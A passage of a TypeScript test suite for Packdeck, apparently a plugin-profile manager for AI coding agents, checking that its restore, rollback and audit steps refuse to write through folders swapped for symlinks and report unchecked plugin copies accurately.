    listings = 0;
    fired = false;
    swapAt = last;
    fs.opendirSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      if (inside(path.resolve(String(file)), copy) && !stamping()) {
        if (listings === swapAt && !fired) {
          fired = true;
          change();
        }
        listings += 1;
      }
      return (opendir as (...args: unknown[]) => fs.Dir)(file, ...rest);
    }) as typeof fs.opendirSync;
    try {
      lines = engine.restore();
    } finally {
      fs.opendirSync = opendir;
      if (fs.lstatSync(homes.gemini).isSymbolicLink()) {
        fs.rmSync(homes.gemini, { recursive: false, force: true });
        fs.renameSync(`${homes.gemini}-moved`, homes.gemini);
      }
    }
    assert.ok(fired, `the change came at the audit's last listing: ${listings} of ${swapAt + 1}`);
    assert.ok(!advised(lines), lines.join("\n"));
    assert.ok(!lines.some((line) => line.includes("reinstall the plugin there")), lines.join("\n"));
  }

  // A copy holding a part Packdeck can read beside one it cannot is not told to be reinstalled: the unreadable one may
  // be anything, so the advice is for no copy that holds a row the audit could not check.
  tamper = true;
  unreadable = true;
  fs.rmSync(copy, { recursive: true, force: true });
  installer.on("Work");
  tamper = false;
  unreadable = false;
  lines = engine.restore();
  assert.ok(!advised(lines), lines.join("\n"));
  assert.ok(lines.some((line) => line.includes("could not be checked, so Packdeck does not know what it holds")), lines.join("\n"));
  assert.ok(!lines.some((line) => line.includes("reinstall the plugin there")), lines.join("\n"));
});

// Restore says only that a location it could not check was not checked, and gives removal advice for a plugin copy only.
test("restore names a location it could not check without telling you to remove it", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const elsewhere = path.join(root, "elsewhere");
  fs.mkdirSync(elsewhere, { recursive: true });
  fs.mkdirSync(homes.gemini, { recursive: true });
  fs.symlinkSync(elsewhere, path.join(homes.gemini, "plugins"), "junction");
  const lines = engine.restore();
  const where = path.join(homes.gemini, "plugins");
  const named = lines.filter((item) => item.includes(where));
  const all = lines.join(String.fromCharCode(10));
  assert.ok(named.some((item) => item.endsWith("could not be checked, so Packdeck does not know what it holds")), all);
  assert.ok(!lines.some((item) => item.includes("remove it to take it out") || item.includes("remove that copy")), all);
});

// A runnable tool server whose name begins with "reference " is still told apart from a named reference: it is reported
// as missing a yes, and a copy's reference is excused only in the file the plugin keeps it in.
test("the copy audit tells a runnable server named like a reference from a reference", () => {
  const entry = { mcpServers: { "reference x": { command: "node", args: ["x.js"] } } };
  const copy = readPayload(filesSource(new Map([[".mcp.json", Buffer.from(JSON.stringify(entry))]])));
  const none = { declarations: [], files: new Map<string, string>(), unreadable: [] };
  assert.deepEqual(unexpectedPayload(copy, none, true).map((item) => item.what), ["tool server reference x without a current yes"]);
  const at = (file: string) => readPayload(filesSource(new Map([[file, Buffer.from('---\nmcpServers: ["github"]\n---\nx\n')]])));
  const kept = at("agents/a.md");
  assert.deepEqual(unexpectedPayload(at("agents/a.md"), kept, true), []);
  assert.deepEqual(unexpectedPayload(at("agents/b.md"), kept, true).map((item) => item.file), ["agents/b.md"]);
});

// A tool server that runs a script of the pack directly is written with the script's interpreter before the script, so
// its written arguments are longer than its source's. The most the source may list is still written, read back from the
// plugin and found whole by the audit, while one more argument in the source is refused.
test("an approved direct-script tool server with the most arguments the source allows is written whole and read back by the audit", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  // The interpreter the first line names by its own path: a Windows program on Windows, which reads no first line, and
  // the account's sh elsewhere.
  const shell = process.platform === "win32" ? path.join(root, "sh.exe") : spawnSync("sh", ["-c", "command -v sh"], { encoding: "utf8" }).stdout.trim();
  if (process.platform === "win32") fs.copyFileSync(path.join(process.env.SystemRoot ?? "C:\Windows", "System32", "whoami.exe"), shell);
  const open = (count: number) => {
    const source = path.join(root, `toolkit-${count}`);
    fs.cpSync(toolkit, source, { recursive: true });
    fs.writeFileSync(path.join(source, "servers", "inert.sh"), `#!${shell.replaceAll("\\", "/")} -e\nexit 0\n`, { mode: 0o755 });
    fs.writeFileSync(path.join(source, ".mcp.json"), JSON.stringify({ mcpServers: { inert: { command: "${CLAUDE_PLUGIN_ROOT}/servers/inert.sh", args: Array.from({ length: count }, (_, index) => `a${index}`) } } }));
    const homes = defaultHomes(path.join(root, `homes-${count}`));
    const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
    const pack = engine.add(source);
    engine.createProfile("Work");
    engine.addToProfile("Work", pack.id);
    const inert = () => (engine.parts() as (Part & { id: string; hash: string; runWith?: string[] })[]).find((part) => part.label === "tool server inert")!;
    return { homes, engine, inert };
  };
  assert.match(open(1025).inert().refused ?? "", /more than Packdeck reads/);

  const { homes, engine, inert } = open(1024);
  engine.on("Work");
  assert.equal(inert().refused, undefined);
  // Windows reads no first line, so the interpreter and its option are written before the script there; on macOS and
  // Linux an absolute first line is left to the system and nothing is added.
  const added = process.platform === "win32" ? 2 : 0;
  const [interpreter, ...options] = inert().runWith ?? [];
  if (added > 0) assert.deepEqual(options, ["-e"]);
  engine.allowPart(inert().id, inert().hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const written = JSON.parse(fs.readFileSync(path.join(plugin, ".mcp.json"), "utf8")).mcpServers.inert as { command: string; args: string[] };
  // The written command is the interpreter; its list is the option, the script, then the source's own arguments.
  assert.equal(written.args.length, 1024 + added);
  if (added > 0) {
    assert.equal(written.args[0], "-e");
    assert.equal(written.command, interpreter);
    assert.match(written.args[1], /inert\.sh$/);
  } else {
    // The script itself is the command, so the account's system reads its first line.
    assert.match(written.command, /servers\/inert\.sh$/);
  }
  assert.deepEqual(written.args.slice(added), Array.from({ length: 1024 }, (_, index) => `a${index}`));
  const copy = readPayload(folderSource(plugin));
  assert.deepEqual(copy.unreadable, []);
  // Codex gives a server no plugin root, so it is written there only when an interpreter, not the script, is the command.
  const files = process.platform === "win32" ? [".mcp.json", "codex-mcp.json", "mcp_config.json"] : [".mcp.json", "mcp_config.json"];
  assert.deepEqual(copy.declarations.filter((item) => item.name === "tool server inert").map((item) => item.file).sort(), files);
});

// A removal has already happened when the agents' copies are checked, so a check that fails or is cut short is named
// beside it rather than reported as a removal that failed.
for (const { fault, damage, says } of [
  {
    fault: "state.json is damaged",
    damage: (_t: TestContext, home: string) => fs.writeFileSync(path.join(home, "state.json"), "{ not json"),
    says: "Packdeck did not check copies in an agent home used before, which it cannot look for (state.json is not valid JSON; fix it or put back a working copy in the Packdeck folder)",
  },
  {
    fault: "a pack that stays cannot be read",
    damage: (t: TestContext, home: string, removed: string) => {
      const read = fs.readFileSync;
      t.mock.method(fs, "readFileSync", (...args: Parameters<typeof fs.readFileSync>) => {
        if (String(args[0]).endsWith(`${path.sep}pack.json`) && !fs.existsSync(path.join(home, "library", removed))) throw Object.assign(new Error("i/o error"), { code: "EIO" });
        return read(...args);
      });
    },
    says: "the agents' copies could not be checked: i/o error",
  },
]) test(`a pack is removed and its yes forgotten even when the agents' copies cannot be checked, since ${fault}`, (t) => {
  const { homes, engine, pack, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const notes = byLabel("tool server notes");
  engine.allowPart(notes.id, notes.hash);
  engine.removeFromProfile("Work", pack.id);
  const stays = engine.add(embedded);
  damage(t, homes.packdeck, pack.id);
  assert.deepEqual(engine.removePack(pack.id), [says]);
  t.mock.restoreAll();
  assert.deepEqual(engine.list().packs.map((item) => item.id), [stays.id]);
  assert.ok(!fs.existsSync(path.join(homes.packdeck, "library", pack.id)));
  assert.ok(!fs.readFileSync(path.join(homes.packdeck, "approvals.json"), "utf8").includes(notes.id));
});

// The engine allows writes under each agent home as it is spelled; restore writes the place a switch through that
// spelling recorded, so a home that is a link to another folder is restored under the same allowed homes.
test("restore under the homes the engine allows puts back a settings file switched through a home link", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(path.join(root, "user"));
  const real = path.join(root, "elsewhere", "gemini");
  fs.mkdirSync(real, { recursive: true });
  const original = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  fs.writeFileSync(path.join(real, "config.json"), original);
  fs.mkdirSync(path.dirname(homes.gemini), { recursive: true });
  fs.symlinkSync(real, homes.gemini, "junction");
  const allowRoots = [homes.packdeck, homes.claude, homes.codex, homes.gemini, homes.grok];
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots, registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(real, "config.json"), "utf8")).plugins["pd-work"], { enabled: true });
  engine.restore();
  assert.equal(fs.readFileSync(path.join(real, "config.json"), "utf8"), original);
});

// A settings file's record belongs to the place it was made for: a folder later replaced by a link to another settings
// folder lends that folder none of its record, so each is restored to what it held before Packdeck.
test("a settings folder replaced by a link lends its record to no other settings file", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const other = path.join(root, "other-gemini");
  const first = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  const second = `${JSON.stringify({ theme: "dark", plugins: { "pd-work": { enabled: false } } }, null, 2)}\n`;
  for (const [folder, text] of [[homes.gemini, first], [other, second]]) {
    fs.mkdirSync(folder, { recursive: true });
    fs.writeFileSync(path.join(folder, "config.json"), text);
  }
  const open = (gemini: string) => openEngine({ home: homes.packdeck, homes: { ...homes, gemini }, allowRoots: [root], registerWithCli: false });
  const pack = open(homes.gemini).add(toolkit);
  open(homes.gemini).createProfile("Work");
  open(homes.gemini).addToProfile("Work", pack.id);
  open(homes.gemini).on("Work");
  const moved = path.join(root, "gemini-moved");
  fs.renameSync(homes.gemini, moved);
  fs.symlinkSync(other, homes.gemini, "junction");
  open(other).on("Work");
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(other, "config.json"), "utf8")).plugins["pd-work"], { enabled: true });
  open(other).restore();
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(other, "config.json"), "utf8")), JSON.parse(second));
});

// A settings file replaced by a link after Packdeck wrote it leads elsewhere: restore writes nothing through it.
test("restore writes nothing through a settings file that became a link", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  fs.mkdirSync(homes.gemini, { recursive: true });
  const settings = path.join(homes.gemini, "config.json");
  fs.writeFileSync(settings, `${JSON.stringify({ theme: "light" }, null, 2)}\n`);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const outside = path.join(root, "outside.json");
  const kept = fs.readFileSync(settings, "utf8");
  fs.writeFileSync(outside, kept);
  fs.renameSync(settings, path.join(root, "config-moved.json"));
  try {
    fs.symlinkSync(outside, settings, "file");
  } catch (error) {
    if ((error as NodeJS.ErrnoException).code === "EPERM") return t.skip("this account cannot make file links");
    throw error;
  }
  const notices = engine.restore();
  assert.equal(fs.readFileSync(outside, "utf8"), kept);
  assert.ok(notices.some((line) => line.endsWith("is no longer where Packdeck wrote it, so Packdeck restored nothing there; put it back and run restore again")), notices.join("\n"));
});

// The place a settings write was read from is the place it writes, checked again after the work just before it.
test("a settings write stops when its home is pointed at another folder just before it", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const text = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  const other = path.join(root, "other-gemini");
  for (const folder of [homes.gemini, other]) {
    fs.mkdirSync(folder, { recursive: true });
    fs.writeFileSync(path.join(folder, "config.json"), text);
  }
  const settings = path.join(homes.gemini, "config.json");
  const engine = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [root],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (path.resolve(file) !== path.resolve(settings)) return;
      fs.renameSync(homes.gemini, path.join(root, "gemini-moved"));
      fs.symlinkSync(other, homes.gemini, "junction");
    },
  });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  assert.throws(() => engine.on("Work"), /config\.json is no longer at /);
  assert.equal(fs.readFileSync(path.join(other, "config.json"), "utf8"), text);
});

// Undoing a write checks the written place first, so a home pointed at another folder holding the same bytes is left
// as it is.
test("a rollback writes nothing to a folder its settings home was pointed at after the write", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  fs.mkdirSync(homes.gemini, { recursive: true });
  const settings = path.join(homes.gemini, "config.json");
  fs.writeFileSync(settings, `${JSON.stringify({ theme: "light" }, null, 2)}\n`);
  const other = path.join(root, "other-gemini");
  let written = "";
  let armed = false;
  const engine = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [root],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (!armed || path.resolve(file) !== path.resolve(path.join(homes.gemini, "skills.json"))) return;
      written = fs.readFileSync(settings, "utf8");
      fs.mkdirSync(other);
      fs.writeFileSync(path.join(other, "config.json"), written);
      fs.renameSync(homes.gemini, path.join(root, "gemini-moved"));
      fs.symlinkSync(other, homes.gemini, "junction");
      throw new Error("stopped after the Antigravity settings write");
    },
  });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  // A saved Antigravity skill switch makes the rewrite write skills.json after config.json, the later write stopped here.
  engine.skillSwitch("review-pr", false, pack.id);
  armed = true;
  assert.throws(() => engine.on("Work"), /could not be fully rolled back.*config\.json is no longer at /s);
  assert.equal(fs.readFileSync(path.join(other, "config.json"), "utf8"), written);
});

// An agent home not made yet is recorded as the place it turns out to be once made, and the audit walks the recorded
// place rather than the spelling now in use.
test("the audit walks the place an agent home was made in, not its spelling through a link pointed elsewhere later", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "first"), path.join(root, "second")];
  for (const folder of [first, second]) fs.mkdirSync(folder);
  const link = path.join(root, "agents");
  fs.symlinkSync(first, link, "junction");
  const gemini = path.join(link, "gemini");
  fs.mkdirSync(gemini, { recursive: true });
  const engine = openEngine({ home: homes.packdeck, homes: { ...homes, gemini }, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  engine.restore();
  const copy = path.join(fs.realpathSync.native(first), "gemini", "plugins", "pd-work");
  fs.mkdirSync(copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mcp_config.json"), JSON.stringify({ mcpServers: { stray: { command: "node", args: ["stray.js"] } } }));
  // While the link still leads to the home, the copy in it is read, not only named as reached through a link.
  assert.ok(engine.restore().some((line) => line.includes(path.join(copy, "mcp_config.json"))));
  fs.unlinkSync(link);
  fs.symlinkSync(second, link, "junction");
  const notices = engine.restore();
  assert.ok(notices.some((line) => line.includes(path.join(copy, "mcp_config.json"))), notices.join("\n"));
});

// A missing place counts as nothing there only when the folders above it, up to one that is there, are plain.
test("a place below a link that leads nowhere is not counted as missing", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const gone = path.join(root, "gone");
  fs.mkdirSync(gone);
  fs.symlinkSync(gone, path.join(root, "dangling"), "junction");
  fs.rmdirSync(gone);
  const home = path.join(root, "dangling", "gemini");
  assert.equal(missingPlainly(path.join(home, "plugins", "pd-work"), path.join(home, "plugins")), false);
  const plain = path.join(root, "plain", "gemini");
  assert.equal(missingPlainly(path.join(plain, "plugins", "pd-work"), path.join(plain, "plugins")), true);
});

// A settings file still where Packdeck wrote it, in a home the library is not opened with now, is named with the home
// restore needs, and restore through that home puts it back.
test("restore names the agent home it needs for a settings file outside the homes it uses now", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(path.join(root, "user"));
  const [first, second] = [path.join(root, "gemini-first"), path.join(root, "gemini-second")];
  const original = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  fs.mkdirSync(first, { recursive: true });
  fs.writeFileSync(path.join(first, "config.json"), original);
  const open = (gemini: string) => {
    const opened = { ...homes, gemini };
    return openEngine({ home: homes.packdeck, homes: opened, allowRoots: [opened.packdeck, opened.claude, opened.codex, opened.gemini, opened.grok], registerWithCli: false });
  };
  const pack = open(first).add(toolkit);
  open(first).createProfile("Work");
  open(first).addToProfile("Work", pack.id);
  open(first).on("Work");
  const written = fs.readFileSync(path.join(first, "config.json"), "utf8");
  const place = path.join(fs.realpathSync.native(first), "config.json");
  const notices = open(second).restore();
  assert.equal(fs.readFileSync(path.join(first, "config.json"), "utf8"), written);
  assert.ok(notices.includes(`${place} is not in an agent home Packdeck uses now, so Packdeck restored nothing there; run restore again with ${fs.realpathSync.native(first)} set as that agent's home`), notices.join("\n"));
  open(first).restore();
  assert.equal(fs.readFileSync(path.join(first, "config.json"), "utf8"), original);
});

// Restore is how every yes is taken back: an agent folder it cannot reach, behind a link that leads nowhere, is named
// as missing with its record kept for later, while the yeses and generated parts are still taken back.
test("restore takes every yes back when a settings file sits behind a link that leads nowhere", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  assert.ok(loadApprovals(homes.packdeck).length > 0);
  const gone = path.join(path.dirname(homes.gemini), "gemini-gone");
  fs.renameSync(homes.gemini, gone);
  fs.symlinkSync(gone, homes.gemini, "junction");
  fs.renameSync(gone, `${gone}-moved`);
  const notices = engine.restore();
  assert.deepEqual(loadApprovals(homes.packdeck), []);
  assert.ok(Object.values(loadState(homes.packdeck).files).some((book) => book.path === path.join(homes.gemini, "config.json")));
  assert.ok(notices.some((line) => line === `Packdeck found ${homes.gemini} missing, so it restored nothing there and kept its record of what it wrote there; hooks and tool servers there may still run. Once that folder is back, run Restore again. If you removed it yourself, make it again with any file in it first.`), notices.join("\n"));
});

// Undoing a write checks the Antigravity copy beside the settings file undone, not the copy the home's spelling leads to
// by then, so a rollback puts back the setting of the copy Packdeck checked when it wrote it.
test("a rollback checks the Antigravity copy beside the settings file it undoes", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "gemini-first"), path.join(root, "gemini-second")];
  for (const folder of [first, second]) fs.mkdirSync(folder);
  const link = path.join(root, "gemini-link");
  fs.symlinkSync(first, link, "junction");
  const linked = { ...homes, gemini: link };
  const runner: CommandRunner = { run: (agent, args) => (agyInstall(linked, agent, args), success) };
  const engine = openEngine({ home: homes.packdeck, homes: linked, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  // A saved Antigravity skill switch makes the rewrite write skills.json after config.json, the later write stopped here.
  engine.skillSwitch("review-pr", false, pack.id);
  const settings = path.join(first, "config.json");
  const on = fs.readFileSync(settings, "utf8");
  assert.deepEqual(JSON.parse(on).plugins["pd-work"], { enabled: true });
  let other = "";
  const hooked = openEngine({
    home: homes.packdeck,
    homes: linked,
    allowRoots: [root],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (path.basename(file) !== "skills.json") return;
      // The home's spelling now leads to a folder whose copy Packdeck did not install.
      other = fs.readFileSync(settings, "utf8");
      fs.writeFileSync(path.join(second, "config.json"), other);
      fs.mkdirSync(path.join(second, "plugins", "pd-work"), { recursive: true });
      fs.writeFileSync(path.join(second, "plugins", "pd-work", "mine.txt"), "put here by hand");
      fs.unlinkSync(link);
      fs.symlinkSync(second, link, "junction");
      throw new Error("stopped after the Antigravity settings write");
    },
  });
  assert.throws(() => hooked.off("Work"), (error: Error) => error.message === "stopped after the Antigravity settings write");
  assert.equal(fs.readFileSync(settings, "utf8"), on);
  assert.equal(fs.readFileSync(path.join(second, "config.json"), "utf8"), other);
});

// Codex's own install runs in the Codex home whose settings Packdeck wrote, as that home resolves, so a spelling that
// leads elsewhere later cannot send it to another home.
test("codex plugin add is pointed at the Codex home whose settings Packdeck wrote", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const real = path.join(root, "codex-real");
  fs.mkdirSync(real);
  fs.mkdirSync(path.dirname(homes.codex), { recursive: true });
  fs.symlinkSync(real, homes.codex, "junction");
  const sent: { args: string[]; home?: string }[] = [];
  const runner: CommandRunner = {
    run: (agent, args, home) => {
      if (agent === "codex") sent.push({ args, home });
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  assert.deepEqual(sent.filter((item) => item.args[1] === "add"), [{ args: ["plugin", "add", "pd-work@packdeck"], home: fs.realpathSync.native(real) }]);
});

// A link to a plugins folder leaves the copy unchecked, so the switch must leave its setting alone.
test("a plugins folder linked to an existing copy does not pass the Antigravity guard", (t) => {
  const sent: string[][] = [];
  const { homes, engine, plugin } = withRunner(t, (_homes, agent, args) => {
    if (agent === "agy") sent.push(args);
  });
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.cpSync(plugin, copy, { recursive: true });
  const settings = path.join(homes.gemini, "config.json");
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"], { enabled: true });
  // The plugins folder is moved whole and linked back, so the copy is the same folder with the same files.
  const moved = path.join(path.dirname(homes.gemini), "plugins-moved");
  fs.renameSync(path.join(homes.gemini, "plugins"), moved);
  fs.symlinkSync(moved, path.join(homes.gemini, "plugins"), "junction");
  sent.length = 0;
  const { effects } = engine.off("Work");
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"], { enabled: true });
  assert.deepEqual(sent.filter((args) => args.includes("pd-work") || args.some((arg) => arg.endsWith("pd-work"))), []);
  const copyPlace = path.join(fs.realpathSync.native(homes.gemini), "plugins", "pd-work");
  assert.ok(effects.includes(`Antigravity's copy at ${copyPlace} could not be checked, since a folder on the way to it is a link or could not be checked, so Packdeck left it as it is; it may still run hooks or tool servers`), effects.join("\n"));
});

// An agent home Packdeck wrote to before is read as the place it was: once a folder above it is a link, what is there
// now is named as unchecked rather than read as that home's copies.
test("an earlier agent home with a folder above it now a link is named rather than read", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const agents = path.join(root, "agents");
  const earlier = path.join(agents, "gemini");
  fs.mkdirSync(earlier, { recursive: true });
  const open = (gemini: string) => openEngine({ home: homes.packdeck, homes: { ...homes, gemini }, allowRoots: [root], registerWithCli: false });
  const pack = open(earlier).add(toolkit);
  open(earlier).createProfile("Work");
  open(earlier).addToProfile("Work", pack.id);
  open(earlier).on("Work");
  open(earlier).restore();
  const place = path.join(fs.realpathSync.native(agents), "gemini");
  const elsewhere = path.join(root, "elsewhere");
  const copy = path.join(elsewhere, "gemini", "plugins", "pd-work");
  fs.mkdirSync(copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mcp_config.json"), JSON.stringify({ mcpServers: { stray: { command: "node", args: ["stray.js"] } } }));
  fs.renameSync(agents, path.join(root, "agents-moved"));
  fs.symlinkSync(elsewhere, agents, "junction");
  const notices = open(homes.gemini).restore();
  assert.ok(notices.includes(`copies Packdeck cannot check, since a folder on the way to this agent home Packdeck wrote to is now a link or cannot be read at ${place} could not be checked, so Packdeck does not know what it holds`), notices.join("\n"));
  assert.ok(!notices.some((line) => line.includes("mcp_config.json")), notices.join("\n"));
  assert.ok(!notices.some((line) => line.includes("remove it to take it out") || line.includes("remove that copy")), notices.join(String.fromCharCode(10)));
});

// Restore is how every yes is taken back: Grok's settings protection stops it changing agents' settings, but not
// withdrawing the yeses or taking hooks and tool servers out of Packdeck's own generated plugins.
test("restore takes every yes back and empties the generated plugins when Grok's protection stops it", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  assert.ok(readPayload(folderSource(plugin)).declarations.length > 0);
  const statePath = path.join(homes.packdeck, "state.json");
  const state = JSON.parse(fs.readFileSync(statePath, "utf8"));
  const grok = path.join(homes.grok, "config.toml");
  fs.mkdirSync(homes.grok, { recursive: true });
  fs.writeFileSync(grok, "[plugins]\npaths = []\n");
  state.files[grok] = { path: grok, backup: null, created: false, entries: [{ pointer: "tarray:plugins.paths/x", before: "absent" }] };
  fs.writeFileSync(statePath, JSON.stringify(state));
  assert.throws(() => engine.restore(), /Grok settings restore is unavailable/);
  assert.deepEqual(loadApprovals(homes.packdeck), []);
  assert.deepEqual(readPayload(folderSource(plugin)).declarations, []);
  assert.equal(fs.readFileSync(grok, "utf8"), "[plugins]\npaths = []\n");
});

// Source: review of restore's audit. A restore stopped by Grok's protection names what a generated plugin it could not verify
// still holds, as a finished restore does, without telling anyone to remove it.
test("restore stopped by Grok's protection gives no advice to remove a generated plugin it could not verify", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  fs.writeFileSync(path.join(plugin, "keep.txt"), "not Packdeck's");
  const statePath = path.join(homes.packdeck, "state.json");
  const state = JSON.parse(fs.readFileSync(statePath, "utf8"));
  const grok = path.join(homes.grok, "config.toml");
  fs.mkdirSync(homes.grok, { recursive: true });
  fs.writeFileSync(grok, "[plugins]\npaths = []\n");
  state.files[grok] = { path: grok, backup: null, created: false, entries: [{ pointer: "tarray:plugins.paths/x", before: "absent" }] };
  fs.writeFileSync(statePath, JSON.stringify(state));
  let message = "";
  assert.throws(() => engine.restore(), (error: Error) => ((message = error.message), /Grok settings restore is unavailable/.test(error.message)));
  assert.ok(message.includes(`${path.join(plugin, "codex-mcp.json")}; Packdeck left that generated plugin as it is`), message);
  assert.ok(!/\bremove\b/.test(message), message);
  assert.ok(fs.existsSync(path.join(plugin, "codex-mcp.json")), "the plugin was left at its name");
});

// When the generated plugins sit behind a link, restore rewrites none of them, and Grok's refusal says so instead of
// claiming they hold nothing; the folder behind the link is left as it was.
test("restore under Grok's protection reports a generated rewrite it skipped behind a link", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const marketplace = path.join(homes.packdeck, "generated", "marketplace");
  fs.renameSync(marketplace, `${marketplace}-real`);
  fs.symlinkSync(`${marketplace}-real`, marketplace, "junction");
  const behind = path.join(`${marketplace}-real`, "plugins", "pd-work");
  const before = readPayload(folderSource(behind)).declarations.length;
  assert.ok(before > 0);
  const statePath = path.join(homes.packdeck, "state.json");
  const state = JSON.parse(fs.readFileSync(statePath, "utf8"));
  const grok = path.join(homes.grok, "config.toml");
  fs.mkdirSync(homes.grok, { recursive: true });
  fs.writeFileSync(grok, "[plugins]\npaths = []\n");
  state.files[grok] = { path: grok, backup: null, created: false, entries: [{ pointer: "tarray:plugins.paths/x", before: "absent" }] };
  fs.writeFileSync(statePath, JSON.stringify(state));
  assert.throws(() => engine.restore(), (error: Error) => /did not finish rewriting/.test(error.message) && !/hold no hooks or tool servers/.test(error.message), "the skipped rewrite is reported");
  assert.equal(readPayload(folderSource(behind)).declarations.length, before, "nothing was written behind the link");
});

// One plugin whose folder is a link does not stop the others from being cleaned.
test("restore still cleans the generated plugins of other profiles when one profile's plugin folder is a link", (t) => {
  const { homes, engine, pack } = withRunner(t, () => {});
  engine.createProfile("Play");
  engine.addToProfile("Play", pack.id);
  engine.on("Play");
  const part = (engine.parts() as Array<{ id: string; hash: string; label: string }>).find((item) => item.label === "tool server notes")!;
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  assert.ok(readPayload(folderSource(path.join(plugins, "pd-work"))).declarations.length > 0);
  const behind = path.join(path.dirname(homes.packdeck), "behind-plugin");
  fs.renameSync(path.join(plugins, "pd-play"), behind);
  fs.symlinkSync(behind, path.join(plugins, "pd-play"), "junction");
  const before = pluginTree(behind);
  assert.ok(readPayload(folderSource(behind)).declarations.length > 0);
  const lines = engine.restore();
  assert.deepEqual(readPayload(folderSource(path.join(plugins, "pd-work"))).declarations, [], "the plugin with a plain route is cleaned");
  assert.deepEqual(pluginTree(behind), before, "nothing was written or removed behind the link");
  assert.ok(lines.some((line) => line.includes("pd-play") && line.includes("did not finish rewriting")) && !lines.some((line) => line.includes("pd-work") && line.includes("did not finish rewriting")), lines.join(String.fromCharCode(10)));
});

// The rule for every effect on a plugin's folders, stated apart from the code that keeps it: each read, change, cleanup
// or publication under the plugin folder or its staging folder follows an accepted route check of that very place, made
// after the effect before it, and a refused check lets nothing follow until another check is accepted. A trace is the
// route checks and effects, in order, each naming its places.
type RouteEvent = { op: "look"; places: string[]; plain: boolean } | { op: "read" | "change" | "cleanup" | "publish"; places: string[]; handle?: true };
